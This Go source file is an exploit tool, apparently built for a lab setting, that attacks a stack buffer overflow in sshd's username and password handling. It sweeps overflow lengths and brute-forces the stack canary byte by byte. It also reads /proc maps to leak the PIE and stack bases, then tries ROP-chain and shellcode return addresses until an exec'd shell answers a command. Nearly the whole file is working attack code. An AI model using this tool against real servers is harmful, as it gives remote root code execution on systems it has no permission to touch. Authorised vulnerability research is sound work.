// Command sneeze drives the SSH handshake directly so the username field can
// be swept byte by byte against the pod's sshd.
//
// A stack buffer overflow in sshd's username handling shows up as a connection
// reset: sshd-session dies and the listener's next child takes over.
package main

import (
	"bytes"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

// fillerFor builds the overflow filler. -pad count makes byte i equal i, so a
// dumped stack word reveals its own offset from the start of the buffer;
// otherwise the pad string is repeated.
func fillerFor(pad string, n int) string {
	if pad == "count" {
		b := make([]byte, n)
		for i := range b {
			b[i] = byte(i)
		}
		return string(b)
	}
	if n <= 0 {
		return ""
	}
	return strings.Repeat(pad, n/len(pad)+1)[:n]
}

// lazyPass is an ssh.AuthMethod that builds its password bytes when the
// request is actually sent, not when the client config is assembled. That is
// what lets the first attempt create the sshd-auth child, the second read that
// child's /proc/<pid>/maps, and the rest aim at addresses it just revealed.
type lazyPass struct {
	user string
	f    func(n int) string
	n    int
	sent bool
}

func (a *lazyPass) Start(*ssh.ClientConfig, ssh.Conn, net.Addr) (string, error) {
	return "password", nil
}

// auth satisfies the unexported marker method of ssh.AuthMethod.
func (a *lazyPass) auth() {}

func (a *lazyPass) Proc(conn ssh.Conn, method string) (bool, error) {
	if a.sent {
		return false, nil
	}
	a.sent = true
	req := struct {
		Username  string
		Service   string
		Method    string
		ChangePwd bool
		Payload   []byte `ssh:"rest"`
	}{Username: a.user, Service: "ssh-connection", Method: method, Payload: ssh.Marshal(&struct{ Password string }{a.f(a.n)})}
	ok, _, err := conn.SendRequest("ssh-connection", true, ssh.Marshal(&req))
	return ok, err
}

func main() {
	host := "127.0.0.1:22"
	mode := "sweep"
	user := "root"
	pass := ""
	auth := "password"
	field := "user"
	payload := ""
	baseHex := "0x555555555000"
	tries := 16
	ntries := 12
	from, to, step := 100, 2000, 100
	pad := "A"
	shellcmd := "id"
	delayMs := 0
	head := ""
	rbpSlot := true
	afrom, ato, astep := int64(0x7ffc00000000), int64(0x7ff000000000), int64(0x2000)
	args := os.Args[1:]
	for i := 0; i < len(args); i++ {
		next := func() string {
			i++
			if i < len(args) {
				return args[i]
			}
			return ""
		}
		switch args[i] {
		case "-host":
			host = next()
		case "-mode":
			mode = next()
		case "-user":
			user = next()
		case "-pass":
			pass = next()
		case "-auth":
			auth = next()
		case "-field":
			field = next()
		case "-payload":
			payload = next()
		case "-from":
			fmt.Sscanf(next(), "%d", &from)
		case "-to":
			fmt.Sscanf(next(), "%d", &to)
		case "-step":
			fmt.Sscanf(next(), "%d", &step)
		case "-pad":
			pad = next()
		case "-delay":
			fmt.Sscanf(next(), "%d", &delayMs)
		case "-shell":
			shellcmd = next()
		case "-base":
			baseHex = next()
		case "-tries":
			fmt.Sscanf(next(), "%d", &tries)
		case "-ntries":
			fmt.Sscanf(next(), "%d", &ntries)
		case "-head":
			head = next()
		case "-afrom":
			fmt.Sscanf(next(), "%x", &afrom)
		case "-ato":
			fmt.Sscanf(next(), "%x", &ato)
		case "-astep":
			fmt.Sscanf(next(), "%x", &astep)
		case "-rbpslot":
			rbpSlot = next() == "yes"
		}
	}

	switch mode {
	case "canscan":
		// One connection carries every candidate as its own USERAUTH_REQUEST:
		// sshd-auth stays alive through all of them until one candidate
		// restores a bad stack canary. -to is the candidate count.
		filler := fillerFor(pad, from)
		prefix, err := hex.DecodeString(payload)
		if err != nil {
			fmt.Printf("bad -payload hex: %v\n", err)
			return
		}
		n := to
		if n <= 0 || n > 255 {
			n = 255
		}
		if alive(host, cfgFor(user, pass, filler, string(prefix), field, 1, n)) {
			fmt.Printf("alive n=%d filler=%d prefix=%x\n", n, from, prefix)
			return
		}
		// Find the smallest prefix [1..hi] that the child serves whole: with a
		// random canary exactly one byte value survives, so the smallest alive
		// prefix pins that value.
		lo, hi := 1, n
		for lo < hi {
			mid := (lo + hi) / 2
			if alive(host, cfgFor(user, pass, filler, string(prefix), field, 1, mid)) {
				hi = mid
				continue
			}
			lo = mid + 1
		}
		if alive(host, cfgFor(user, pass, filler, string(prefix), field, 1, lo)) {
			fmt.Printf("survivor byte=%02x\n", lo-1)
			return
		}
		fmt.Printf("no survivor below %d\n", lo)
	case "tries":
		// How many password attempts does one connection allow? Each
		// AuthMethod is one USERAUTH_REQUEST on the same sshd-auth child,
		// which shares one stack canary for the whole connection. The
		// attempts carry distinct printable passwords.
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		for i := 0; i < step; i++ {
			if auth == "kbd" {
				// A slow callback keeps the child alive so its maps can be
				// read while the connection is still open.
				cfg.Auth = append(cfg.Auth, ssh.KeyboardInteractive(func(name, instruction string, questions []string, echos []bool) ([]string, error) {
					if delayMs > 0 {
						time.Sleep(time.Duration(delayMs) * time.Millisecond)
					}
					return make([]string, len(questions)), nil
				}))
				continue
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(pass+fmt.Sprintf("-%d", i)))
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("attempts=%d %s | %s\n", step, classify(err), firstLine(err.Error()))
			return
		}
		c.Close()
		fmt.Printf("logind after %d attempts\n", step)
	case "guess":
		// Send -step random 8-byte canary candidates after -from filler and
		// report which ones leave the child alive.
		filler := fillerFor(pad, from)
		for i := 0; i < step; i++ {
			var b [8]byte
			for j := range b {
				b[j] = byte(rand.IntN(255) + 1)
			}
			out := attempt(host, user+filler+string(b[:]), pass, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("hit %x -> %s\n", b, out)
			}
		}
	case "canary":
		// Sweep one guessed byte after a filler of -from bytes, with -payload
		// holding the already-known low bytes as hex. A guess that leaves the
		// child alive answers "auth-fejl". -field picks username or password.
		filler := fillerFor(pad, from)
		base, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		for v := 1; v < 256; v++ {
			cand := filler + string(base) + string([]byte{byte(v)})
			u, p := user, pass
			if field == "pass" {
				p = pass + cand
			} else {
				u = user + cand
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("pos=%d guess=%02x -> %s\n", len(base), v, out)
			}
		}
	case "rop":
		// Send filler + known canary bytes + the ROP chain, all as one
		// field value, then report how far the handshake got.
		filler := fillerFor(pad, from)
		body, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		u, p := user, pass
		if field == "pass" {
			p = pass + filler + string(body)
		} else {
			u = user + filler + string(body)
		}
		fmt.Println(attempt(host, u, p, auth))
	case "pwlist":
		// Busybox sshd serves auth in the listener, so a wrong password
		// costs one connection and nothing else. -payload holds candidates
		// separated by spaces; the first that logs in is printed.
		for i, cand := range strings.Fields(payload) {
			out := attempt(host, user, cand, auth)
			fmt.Printf("%-3d %-24s %s\n", i, cand, out)
			if out == "logind" {
				return
			}
		}
	case "multi":
		// One USERAUTH_REQUEST per filler length, all on one connection, so a
		// single sshd-auth child serves them and dies on the first length that
		// overwrites the return address. Pair with gdb in the lab: the child
		// stops on SIGSEGV at the first crashing length.
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		for n := from; n < from+step; n++ {
			filler := fillerFor(pad, n)
			if field == "pass" {
				cfg.Auth = append(cfg.Auth, ssh.Password(pass+filler))
			} else {
				cfg.User = user + filler
				cfg.Auth = append(cfg.Auth, ssh.Password(pass))
			}
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("multi from=%d n=%d %s | %s\n", from, step, classify(err), firstLine(err.Error()))
			return
		}
		c.Close()
		fmt.Printf("multi from=%d n=%d alive\n", from, step)
	case "roptries":
		// Test base candidates inside one connection: the child that serves
		// the connection holds one canary and one PIE base, so all
		// candidates share them. -payload is filler-less hex for
		// canary + saved registers + chain; -from is the filler length. The
		// byte at -from+16, the low byte of the overwritten return address,
		// is replaced by the candidate. A run that reports logind means that
		// candidate's chain ran.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         25 * time.Second,
		}
		for i := 0; i < step; i++ {
			b := make([]byte, len(raw))
			copy(b, raw)
			b[16] = byte(i)
			cfg.Auth = append(cfg.Auth, ssh.Password(pass+filler+string(b)))
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("candidates=%d %s | %s\n", step, classify(err), firstLine(err.Error()))
			return
		}
		c.Close()
		fmt.Printf("logind after %d candidates: last low byte %02x\n", step, byte(step-1))
	case "peek":
		// Log in, then keep the connection busy with a slow command: the auth
		// child lives as long as the connection does, so while the command
		// runs its /proc entries can be read. The auth child's first mapping
		// is the PIE base a ROP chain needs, and its [stack] mapping is where
		// the overflowed frame sits.
		// With keyboard-interactive the child blocks waiting for our answer,
		// which is the moment to read it; with password auth the child stays
		// up while a session command runs.
		var method ssh.AuthMethod
		if auth == "kbd" {
			method = ssh.KeyboardInteractive(func(_, _ string, questions []string, _ []bool) ([]string, error) {
				replies := make([]string, len(questions))
				for i := range replies {
					replies[i] = pass
				}
				time.Sleep(time.Duration(delayMs) * time.Millisecond)
				peekChildren()
				return replies, nil
			})
		} else {
			method = ssh.Password(pass)
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{method},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         25 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("peek %s | %s\n", classify(err), firstLine(err.Error()))
			return
		}
		defer c.Close()
		fmt.Println("peek ok")
		hold, err := c.NewSession()
		if err != nil {
			fmt.Println("peek session:", err)
			return
		}
		defer hold.Close()
		go hold.Run(fmt.Sprintf("sleep %d", 1+delayMs/1000))
		time.Sleep(600 * time.Millisecond)
		peekChildren()
	case "base":
		// One connection per candidate from -base, 0x1000 apart. Each attempt
		// gets a fresh sshd-auth child with its own canary and PIE base, so a
		// candidate that reports something other than a crash is the one
		// whose chain ran: the child called execve("/bin/sh") and the shell
		// is reachable on that connection.
		filler := fillerFor(pad, from)
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			b := start + int64(i)*0x1000
			u, p := user, pass
			body := filler + string(chain(b))
			if field == "pass" {
				p += body
			} else {
				u += body
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("base=%#x -> %s\n", b, out)
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tries, start)
	case "map":
		// -prefix holds the exact bytes for the low region (buffer plus the
		// length field just after it), then filler runs on from there. The
		// password's crash starts at length 66 while 65 is clean, which fits
		// a 64-byte buffer followed by a size that must stay <= 65, so the
		// return address is further out and this finds which offsets matter.
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		for n := from; n <= to; n += step {
			var body []byte
			body = append(body, raw...)
			if n > len(raw) {
				body = append(body, []byte(fillerFor(pad, n-len(raw)))...)
			}
			u, p := user, pass
			if field == "pass" {
				p += string(body)
			} else {
				u += string(body)
			}
			out := attempt(host, u, p, auth)
			fmt.Printf("%-6d %s\n", n, out)
		}
	case "canary2":
		// Byte-by-byte canary recovery. The password covers only the canary
		// slot: filler up to -from, the guessed prefix, then zeros up to -to
		// (the saved rbp is left intact, so a correct prefix lets the child
		// return cleanly and the connection answers instead of crashing).
		filler := fillerFor(pad, from)
		if to <= from {
			to = from + 8
		}
		var prefix []byte
		for pos := from; pos < to; pos++ {
			found := -1
			for g := 0; g < 256; g++ {
				body := make([]byte, to)
				copy(body, filler)
				copy(body[from:], prefix)
				body[pos] = byte(g)
				u, p := user, pass
				if field == "pass" {
					p += string(body)
				} else {
					u += string(body)
				}
				out := attempt(host, u, p, auth)
				if out != "reset (crash?)" && out != "eof" {
					fmt.Printf("pos=%d guess=%02x -> %s\n", pos, g, out)
					found = g
					break
				}
			}
			if found < 0 {
				fmt.Printf("pos=%d no survivor\n", pos)
				return
			}
			prefix = append(prefix, byte(found))
		}
		fmt.Printf("canary=%s\n", hex.EncodeToString(prefix))
	case "chainn":
		// Several base candidates over ONE connection: sshd-auth serves every
		// USERAUTH_REQUEST in a single child (the lab allows 12 with
		// PasswordRetry), and they share one canary and one PIE base. The
		// first candidate whose chain restores rbp/rsp authenticates, so the
		// surviving index names the base.
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		batch := ntries
		if batch < 1 {
			batch = 12
		}
		tried := 0
		for tried < tries {
			var methods []ssh.AuthMethod
			for j := 0; j < batch && tried < tries; j++ {
				b := start + int64(tried)*0x1000
				u, p := user, pass
				if field == "pass" {
					p += string(fillerFor(pad, from)) + string(chain(b))
				} else {
					u += string(fillerFor(pad, from)) + string(chain(b))
				}
				methods = append(methods, ssh.Password(p))
				tried++
			}
			cfg := &ssh.ClientConfig{
				User:            user,
				Auth:            methods,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("SURVIVOR base=%#x shell said: %q\n", start+int64(tried-batch)*0x1000, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tried, start)
	case "chain2":
		// The slot at 64 behaves like a size, not a random canary: one byte
		// there (value <= 65) is clean while more bytes crash, and fixing it
		// to 01 makes every offset out to 152 answer the same. So the block
		// is: exact 8 bytes at 64 (-head, little-endian size), optional 8
		// bytes for the saved rbp (-rbpslot), then ret, rdi, execve.
		filler := fillerFor(pad, from)
		hb, err := decodeHex(head)
		if err != nil {
			fmt.Println("head:", err)
			return
		}
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			b := start + int64(i)*0x1000
			var body []byte
			body = append(body, []byte(filler)...)
			body = append(body, hb...)
			if len(hb) < 8 {
				body = append(body, []byte(fillerFor(pad, 8-len(hb)))...)
			}
			if rbpSlot {
				body = append(body, []byte(fillerFor(pad, 8))...)
			}
			body = append(body, chain(b)[16:]...)
			u, p := user, pass
			if field == "pass" {
				p += string(body)
			} else {
				u += string(body)
			}
			cfg := &ssh.ClientConfig{
				User:            u,
				Auth:            []ssh.AuthMethod{ssh.Password(p)},
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("base=%#x shell said: %q\n", b, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tries, start)
	case "chain":
		// Like base, but a candidate that survives is checked for a real
		// shell instead of only for a clean verdict: the chain exec'd
		// /bin/sh on this very connection, so the session channel is the
		// shell's stdio. Stops at the first candidate that answers.
		filler := fillerFor(pad, from)
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			b := start + int64(i)*0x1000
			u, p := user, pass
			if field == "pass" {
				p += filler + string(chain(b))
			} else {
				u += filler + string(chain(b))
			}
			cfg := &ssh.ClientConfig{
				User:            u,
				Auth:            []ssh.AuthMethod{ssh.Password(p)},
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         25 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("base=%#x shell said: %q\n", b, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tries, start)
	case "stackhitn":
		// stackhit batched over one connection: sshd-auth serves every
		// USERAUTH_REQUEST of a connection in the same child, so -ntries
		// consecutive 8-byte candidates share one handshake, one canary and
		// one stack layout. The first candidate that does not crash is
		// followed up with a session channel.
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		pb, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		batch := ntries
		if batch < 1 {
			batch = 6
		}
		var hb []byte
		if head != "" {
			var err error
			hb, err = decodeHex(head)
			if err != nil {
				fmt.Println("head:", err)
				return
			}
		}
		tried := 0
		for tried < tries {
			first := start + int64(tried)*int64(step)
			var methods []ssh.AuthMethod
			for j := 0; j < batch && tried < tries; j++ {
				b := start + int64(tried)*int64(step)
				var body []byte
				if pad == "nop" {
					body = append(body, bytes.Repeat([]byte{0x90}, from)...)
				} else {
					body = append(body, []byte(fillerFor(pad, from))...)
				}
				if len(hb) > 0 {
					body = append(body, hb...)
					if len(hb) < 8 {
						body = append(body, []byte(fillerFor(pad, 8-len(hb)))...)
					}
				} else {
					body = append(body, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41)
				}
				body = append(body, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41)
				body = append(body, byte(b), byte(b>>8), byte(b>>16), byte(b>>24),
					byte(b>>32), byte(b>>40), byte(b>>48), byte(b>>56))
				body = append(body, pb...)
				u, p := user, pass
				if field == "pass" {
					p += string(body)
				} else {
					u += string(body)
				}
				methods = append(methods, ssh.Password(p))
				tried++
			}
			cfg := &ssh.ClientConfig{
				User:            user,
				Auth:            methods,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("SURVIVOR window=%#x..%#x shell said: %q\n", first, first+int64(batch)*8, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d candidates from %#x\n", tried, start)
	case "stackhit":
		// Stack sweep that checks for a real shell instead of only a clean
		// verdict: filler, junk over the two slots after the 64-byte buffer,
		// the candidate address in the return slot, then the sled and
		// shellcode. A candidate that answers is the one that pointed at the
		// sled, so the session channel on that connection is the child's
		// stdio and -shell runs there.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			addr := start + int64(i)*8
			body := make([]byte, 16)
			word(body, 8, addr)
			body = append(body, raw...)
			u, p := user, pass
			if field == "pass" {
				p += filler + string(body)
			} else {
				u += filler + string(body)
			}
			cfg := &ssh.ClientConfig{
				User:            u,
				Auth:            []ssh.AuthMethod{ssh.Password(p)},
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         20 * time.Second,
			}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				continue
			}
			sess, err := c.NewSession()
			if err != nil {
				c.Close()
				continue
			}
			w, err := sess.StdinPipe()
			out, err := sess.StdoutPipe()
			if err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if err = sess.Shell(); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
				sess.Close()
				c.Close()
				continue
			}
			buf := make([]byte, 16384)
			got := make(chan string, 1)
			go func() {
				n, _ := io.ReadAtLeast(out, buf, 1)
				got <- string(buf[:n])
			}()
			select {
			case s := <-got:
				fmt.Printf("addr=%#x shell said: %q\n", addr, s)
				sess.Close()
				c.Close()
				return
			case <-time.After(4 * time.Second):
				sess.Close()
				c.Close()
			}
		}
		fmt.Printf("tried %d addresses from %#x\n", tries, start)
	case "stack":
		// Jump into the username buffer itself: filler to the end of the
		// 64-byte buffer, junk over the two slots after it, then the return
		// address pointing at -base plus i*8, then the NOP sled and
		// shellcode. Each candidate is its own connection, so the child that
		// answers tells whether that stack address held the sled.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		start, err := strconv.ParseInt(baseHex, 0, 64)
		if err != nil {
			fmt.Println("base:", err)
			return
		}
		for i := 0; i < tries; i++ {
			addr := start + int64(i)*8
			body := make([]byte, 16)
			word(body, 8, addr)
			body = append(body, raw...)
			u, p := user, pass
			if field == "pass" {
				p += filler + string(body)
			} else {
				u += filler + string(body)
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("addr=%#x -> %s\n", addr, out)
			}
		}
		fmt.Printf("tried %d addresses from %#x\n", tries, start)
	case "pwn":
		// One attempt with the chain, then talk to the shell the chain
		// exec'd: sshd-auth's stdio is the channel, so a line written to the
		// session is a command line and its output comes back.
		filler := fillerFor(pad, from)
		raw, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{ssh.Password(pass + filler + string(raw))},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         25 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("auth %s | %s\n", classify(err), firstLine(err.Error()))
			return
		}
		defer c.Close()
		sess, err := c.NewSession()
		if err != nil {
			fmt.Println("session:", err)
			return
		}
		defer sess.Close()
		w, err := sess.StdinPipe()
		if err != nil {
			fmt.Println("stdin:", err)
			return
		}
		out, err := sess.StdoutPipe()
		if err != nil {
			fmt.Println("stdout:", err)
			return
		}
		if err = sess.Shell(); err != nil {
			fmt.Println("shell:", err)
			return
		}
		if _, err = io.WriteString(w, shellcmd+"\n"); err != nil {
			fmt.Println("write:", err)
			return
		}
		buf := make([]byte, 8192)
		got := make(chan string, 1)
		go func() {
			n, _ := io.ReadAtLeast(out, buf, 1)
			got <- string(buf[:n])
		}()
		select {
		case s := <-got:
			fmt.Printf("shell said: %q\n", s)
		case <-time.After(6 * time.Second):
			fmt.Println("shell silent")
		}
	case "sweep":
		for n := from; n <= to; n += step {
			filler := fillerFor(pad, n)
			u, p := user, pass
			if field == "pass" {
				p = pass + filler
			} else {
				u = user + filler
			}
			out := attempt(host, u, p, auth)
			fmt.Printf("%-6d %s\n", n, out)
		}
	case "probe":
		fmt.Println(attempt(host, user, pass, auth))
	case "hold":
		// Block the handshake on a keyboard-interactive reply and watch /proc
		// meanwhile. The sshd-auth child serving this connection lives as long
		// as the connection does, so its first mapping gives the PIE base the
		// ROP chain needs and [stack] gives the frame the overflow reaches.
		seen := map[string]bool{}
		stop := make(chan struct{})
		go func() {
			t := time.NewTicker(30 * time.Millisecond)
			defer t.Stop()
			for {
				select {
				case <-t.C:
					dumpAuthChildren(seen)
				case <-stop:
					return
				}
			}
		}()
		method := ssh.KeyboardInteractive(func(_, _ string, qs []string, _ []bool) ([]string, error) {
			fmt.Printf("hold: callback in, %d questions\n", len(qs))
			time.Sleep(time.Duration(delayMs) * time.Millisecond)
			fmt.Println("hold: callback out")
			r := make([]string, len(qs))
			for i := range r {
				r[i] = pass
			}
			return r, nil
		})
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            []ssh.AuthMethod{method},
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         30 * time.Second,
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err == nil {
			fmt.Println("hold: logind")
			c.Close()
		} else {
			fmt.Println("hold:", classify(err), firstLine(err.Error()))
		}
		close(stop)
		time.Sleep(80 * time.Millisecond)
		dumpAuthChildren(seen)
	case "bases":
		// Sample how much the PIE base and the stack of a freshly exec'd
		// sshd-auth vary. Our own copy runs as webapp, so its maps are
		// readable while the root-owned ones are not, and the spread decides
		// whether a blind ROP sweep is feasible at all.
		for i := 0; i < tries; i++ {
			argv := strings.Fields(payload)
			c := exec.Command(argv[0], argv[1:]...)
			pw, err := c.StdinPipe()
			if err != nil {
				fmt.Println("bases pipe:", err)
				return
			}
			var out bytes.Buffer
			c.Stdout, c.Stderr = &out, &out
			if err := c.Start(); err != nil {
				fmt.Println("bases start:", err)
				return
			}
			time.Sleep(time.Duration(40+delayMs) * time.Millisecond)
			m, err := os.ReadFile("/proc/" + strconv.Itoa(c.Process.Pid) + "/maps")
			if err != nil {
				fmt.Printf("bases %d pid=%d err=%v\n", i, c.Process.Pid, err)
			} else {
				lines := strings.Split(strings.TrimRight(string(m), "\n"), "\n")
				var exe, stack string
				for _, l := range lines {
					if strings.Contains(l, "sshd") && exe == "" {
						exe = l
					}
					if strings.HasSuffix(l, "[stack]") {
						stack = l
					}
				}
				fmt.Printf("bases %d n=%d exe=%s stk=%s\n", i, len(lines), exe, stack)
				if len(lines) <= 1 {
					fmt.Printf("bases %d out=%q\n", i, firstLine(out.String()))
				}
			}
			pw.Close()
			c.Process.Kill()
			c.Wait()
		}
	case "known":
		// Start our own sshd on another port, read its mappings (our copy
		// runs as webapp, so they are readable), and sweep the return slot
		// against that known layout. The offset that survives here is the
		// frame depth to use against the real listener, where only the stack
		// top is unknown.
		argv := strings.Fields(payload)
		srv := exec.Command(argv[0], argv[1:]...)
		spw, err := srv.StdinPipe()
		if err != nil {
			fmt.Println("known pipe:", err)
			return
		}
		srv.Stdout, srv.Stderr = io.Discard, io.Discard
		if err := srv.Start(); err != nil {
			fmt.Println("known start:", err)
			return
		}
		time.Sleep(400 * time.Millisecond)
		m, err := os.ReadFile("/proc/" + strconv.Itoa(srv.Process.Pid) + "/maps")
		if err != nil {
			fmt.Println("known maps:", err)
			spw.Close()
			srv.Process.Kill()
			return
		}
		var base, top int64
		for _, l := range strings.Split(string(m), "\n") {
			f := strings.Fields(l)
			if len(f) < 2 {
				continue
			}
			lo, _ := strconv.ParseInt(strings.SplitN(f[0], "-", 2)[0], 16, 64)
			if base == 0 && strings.Contains(l, "sshd") {
				base = lo
			}
			if strings.HasSuffix(l, "[stack]") {
				hi, _ := strconv.ParseInt(strings.SplitN(f[0], "-", 2)[1], 16, 64)
				top = hi
			}
		}
		fmt.Printf("known pid=%d base=%#x stacktop=%#x\n", srv.Process.Pid, base, top)
		sled := bytes.Repeat([]byte{0xc3}, tries)
		head, err := decodeHex(hexOr(head, "0100000000000000"))
		if err != nil {
			fmt.Println("known head:", err)
			return
		}
		regs := bytes.Repeat([]byte{0x41}, 40)
		for off := int64(from); off <= int64(to); off += int64(step) {
			var body []byte
			body = append(body, sled...)
			body = append(body, head...)
			body = append(body, regs...)
			var a [8]byte
			v := top - off
			for i := 0; i < 8; i++ {
				a[i] = byte(v >> (8 * i))
			}
			body = append(body, a[:]...)
			u, p := user, pass
			if field == "pass" {
				p = pass + string(body)
			} else {
				u = user + string(body)
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("known HIT off=%#d addr=%#x -> %s\n", off, v, out)
			}
		}
